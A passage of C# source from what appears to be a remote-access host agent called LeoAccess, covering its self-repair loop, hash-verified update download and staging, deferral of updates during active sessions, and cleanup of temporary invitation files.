        }
        catch (Exception ex)
        {
            _log.Warn($"Host self-repair loop stopped: {ex.Message}");
        }
    }

    private async Task RunSelfRepairCheckAsync(CancellationToken ct)
    {
        if (ct.IsCancellationRequested || _revoked || _updateRestartInitiated)
            return;

        try
        {
            var exe = Path.Combine(_store.ProgramDir, AgentConfigStore.AgentExecutableName);
            var legacyExe = Path.Combine(_store.ProgramDir, AgentConfigStore.LegacyAgentExecutableName);
            var asset = Path.Combine(_store.ProgramDir, "Assets", "blank.ico");
            var missingBinary = !File.Exists(exe) && !File.Exists(legacyExe);
            var missingAsset = !File.Exists(asset);
            if (missingBinary || missingAsset)
                _log.Warn($"Host self-repair detected missing artifact (binary={missingBinary}, asset={missingAsset}).");

            // Repair supervision (and purge legacy VBS one-shots) first, then schedule
            // the current secure-desktop helper refresh.
            AgentInstaller.EnsureSupervisionEnabled(_log);
            AgentInstaller.EnsureSecureDesktopServiceCurrent(_log);

            await CheckAndApplyHostUpdateAsync(
                missingBinary || missingAsset ? "Local self-repair (missing artifact)" : "Periodic self-repair",
                ct,
                forceRepair: missingBinary || missingAsset,
                expectedSha256: null);
        }
        catch (OperationCanceledException) when (ct.IsCancellationRequested)
        {
        }
        catch (Exception ex)
        {
            _log.Warn($"Host self-repair check failed: {ex.Message}");
        }
    }

    private void StartBackgroundUpdateCheck(string triggerReason)
    {
        _ = Task.Run(() => CheckAndApplyHostUpdateAsync(triggerReason, _cts.Token, forceRepair: false, expectedSha256: null));
    }

    private async Task CheckAndApplyHostUpdateAsync(
        string triggerReason,
        CancellationToken ct,
        bool forceRepair = false,
        string? expectedSha256 = null)
    {
        if (ct.IsCancellationRequested || _revoked || _updateRestartInitiated)
            return;

        if (!IsRunningFromInstalledProgramDirectory())
        {
            _lastUpdateCheckUtc = DateTimeOffset.UtcNow;
            return;
        }

        if (!await _updateLock.WaitAsync(0, ct))
            return;

        try
        {
            _lastUpdateCheckUtc = DateTimeOffset.UtcNow;
            if (string.IsNullOrWhiteSpace(_accessToken))
                await AuthenticateAsync(force: false, ct);
            if (string.IsNullOrWhiteSpace(_accessToken) || string.IsNullOrWhiteSpace(_config.BackendBaseUrl))
                return;

            if (!Uri.TryCreate(_config.BackendBaseUrl, UriKind.Absolute, out var backendUri))
                return;

            _updateHttp.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", _accessToken);
            var updateService = new ReleaseUpdateService(
                _updateHttp,
                allowInsecureLoopbackForTesting: IsLoopbackUri(backendUri));

            var feedUrl = $"{_config.BackendBaseUrl.TrimEnd('/')}/api/updates/host/latest";
            var currentVersion = GetAgentVersion();
            var installedPackageSha256 = GetInstalledPackageSha256();
            var forceForExpected = forceRepair
                || (!string.IsNullOrWhiteSpace(expectedSha256)
                    && !string.Equals(installedPackageSha256, expectedSha256.Trim(), StringComparison.OrdinalIgnoreCase));
            var check = await updateService.CheckForUpdateAsync(
                feedUrl,
                currentVersion,
                ct,
                installedPackageSha256,
                forceForExpected);
            if (!check.UpdateAvailable || check.Manifest is null)
                return;

            if (_pendingHostUpdate is { Success: true, Manifest: { } pendingManifest }
                && string.Equals(pendingManifest.Sha256, check.Manifest.Sha256, StringComparison.OrdinalIgnoreCase))
            {
                TryApplyStagedHostUpdateIfIdle(triggerReason);
                return;
            }

            _log.Info($"Host update {check.Manifest.Version} available (trigger: {triggerReason}); downloading and verifying.");
            var staged = await updateService.DownloadAndStageUpdateAsync(
                check.Manifest,
                AgentConfigStore.AgentExecutableName,
                progress: null,
                cancellationToken: ct,
                alternateExecutableName: AgentConfigStore.LegacyAgentExecutableName);
            if (!staged.Success || string.IsNullOrWhiteSpace(staged.PayloadDirectory) || string.IsNullOrWhiteSpace(staged.StagingRoot))
            {
                _log.Warn($"Host update staging aborted: {staged.Message}");
                return;
            }

            _pendingHostUpdate = staged;
            _log.Info($"Host update {check.Manifest.Version} verified and staged safely.");
            TryApplyStagedHostUpdateIfIdle(triggerReason);
        }
        catch (OperationCanceledException) when (ct.IsCancellationRequested)
        {
        }
        catch (Exception ex)
        {
            _log.Warn($"Host update check failed ({triggerReason}): {ex.Message}");
        }
        finally
        {
            _updateLock.Release();
        }
    }

    private void TryApplyStagedHostUpdateIfIdle(string reason)
    {
        if (_updateRestartInitiated || _revoked || _activeSessionId is not null)
        {
            if (_pendingHostUpdate is { Success: true } && _activeSessionId is not null)
                _log.Info($"Deferring staged Host update until active remote session {_activeSessionId} ends ({reason}).");
            return;
        }

        var staged = _pendingHostUpdate;
        if (staged is not { Success: true }
            || string.IsNullOrWhiteSpace(staged.PayloadDirectory)
            || string.IsNullOrWhiteSpace(staged.StagingRoot)
            || !Directory.Exists(staged.PayloadDirectory))
        {
            return;
        }

        if (!IsRunningFromInstalledProgramDirectory())
            return;

        _updateRestartInitiated = true;
        _pendingHostUpdate = null;

        try
        {
            // Reserve the new hash for the exact installed Agent path before the
            // file swap. The SYSTEM helper accepts this only from the currently
            // trusted Agent over the authenticated pipe; if the old helper predates
            // REGISTER-CLIENT the elevated refresh task in AgentInstaller completes
            // the one-time bootstrap after the swap.
            try
            {
                var payloadExe = Path.Combine(staged.PayloadDirectory, AgentConfigStore.AgentExecutableName);
                if (!File.Exists(payloadExe))
                    payloadExe = Path.Combine(staged.PayloadDirectory, AgentConfigStore.LegacyAgentExecutableName);
                var installedExe = Environment.ProcessPath;
                if (File.Exists(payloadExe) && !string.IsNullOrWhiteSpace(installedExe))
                {
                    var nextHash = SecureDesktopClientTrust.ComputeSha256(payloadExe);
                    var response = SecureDesktopPipeClient.RegisterCurrentClientHash(installedExe, nextHash);
                    if (response?.StartsWith("OK", StringComparison.OrdinalIgnoreCase) == true)
                        _log.Info("Pre-registered the staged Host update with the SYSTEM secure-desktop helper.");
                    else
                        _log.Warn($"Secure-desktop pre-registration returned: {response ?? "no response"}");
                }
            }
            catch (Exception ex)
            {
                _log.Warn($"Secure-desktop pre-registration failed: {ex.Message}");
            }

            _log.Info($"Applying Host update {staged.Manifest?.Version} cleanly ({reason}); preserving identity, config, permissions, and user files.");
            HostUpdateLauncher.Launch(
                staged.PayloadDirectory,
                staged.StagingRoot,
                ResolveUpdateTargetDirectory(),
                AgentConfigStore.AgentExecutableName,
                Environment.ProcessId,
                _config.BackendBaseUrl,
                staged.Manifest?.Sha256);
            _cts.Cancel();
        }
        catch (Exception ex)
        {
            _updateRestartInitiated = false;
            _log.Warn($"Could not launch Host updater: {ex.Message}");
        }
    }

    private bool IsRunningFromInstalledProgramDirectory()
    {
        try
        {
            var processDir = Path.GetDirectoryName(Environment.ProcessPath);
            if (string.IsNullOrWhiteSpace(processDir))
                return false;

            var normalizedProcess = Path.GetFullPath(processDir).TrimEnd('\\', '/');
            var normalizedProgram = Path.GetFullPath(_store.ProgramDir).TrimEnd('\\', '/');
            return string.Equals(normalizedProcess, normalizedProgram, StringComparison.OrdinalIgnoreCase)
                || IsMachineWideAgentDirectory(normalizedProcess);
        }
        catch
        {
            return false;
        }
    }

    private string ResolveUpdateTargetDirectory()
    {
        try
        {
            var processDir = Path.GetDirectoryName(Environment.ProcessPath);
            if (!string.IsNullOrWhiteSpace(processDir))
            {
                var normalized = Path.GetFullPath(processDir).TrimEnd('\\', '/');
                if (IsMachineWideAgentDirectory(normalized))
                    return normalized;
            }
        }
        catch
        {
            // Fall back to the per-user program directory.
        }

        return _store.ProgramDir;
    }

    internal static bool IsMachineWideAgentDirectory(string directory)
    {
        // A machine-wide Host install keeps the Agent beside the service/installer.
        // The interactive Agent is launched elevated by the service, so it can safely
        // replace its own executable and tray icon in Program Files.
        if (File.Exists(Path.Combine(directory, "LeoAccess.Host.Service.exe"))
            || File.Exists(Path.Combine(directory, "LeoAccess.Host.Installer.exe")))
        {
            return true;
        }

        var programFiles = Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles);
        if (string.IsNullOrWhiteSpace(programFiles))
            return false;

        var hostRoot = Path.Combine(programFiles, "LeoAccess")
            .TrimEnd('\\', '/') + Path.DirectorySeparatorChar;
        return directory.StartsWith(hostRoot, StringComparison.OrdinalIgnoreCase);
    }

    private async Task RunPendingSourceDocCleanupAsync(CancellationToken ct)
    {
        var tempCleaned = false;
        while (!ct.IsCancellationRequested)
        {
            try
            {
                var config = _store.Load();
                if (SourceInvitationTracker.CleanupPendingSourceDocs(config, _log))
                    _store.Save(config);

                if (!tempCleaned)
                {
                    SourceInvitationTracker.CleanupMacroTempFolders(_log);
                    tempCleaned = true;
                }
            }
            catch (Exception ex)
            {
                _log.Warn($"Pending invitation document cleanup retry failed: {ex.Message}");
            }

            try
            {
                await Task.Delay(TimeSpan.FromSeconds(15), ct).ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                break;
            }
        }
    }

    private string? GetInstalledPackageSha256()
    {
        try
        {
            var path = Path.Combine(_store.ProgramDir, "agent-pin.txt");
            if (!File.Exists(path))
                return null;
            var value = File.ReadAllText(path).Trim().ToLowerInvariant();
            return value.Length == 64 && value.All(c => c is >= '0' and <= '9' or >= 'a' and <= 'f')
                ? value
                : null;
        }
        catch
        {
            return null;
        }
    }

    private static string GetAgentVersion()
    {
        var raw = typeof(AgentRuntime).Assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion
            ?? typeof(AgentRuntime).Assembly.GetName().Version?.ToString(3)
            ?? "1.0.0";
        var plus = raw.IndexOf('+');
        return plus >= 0 ? raw[..plus] : raw;
    }
}
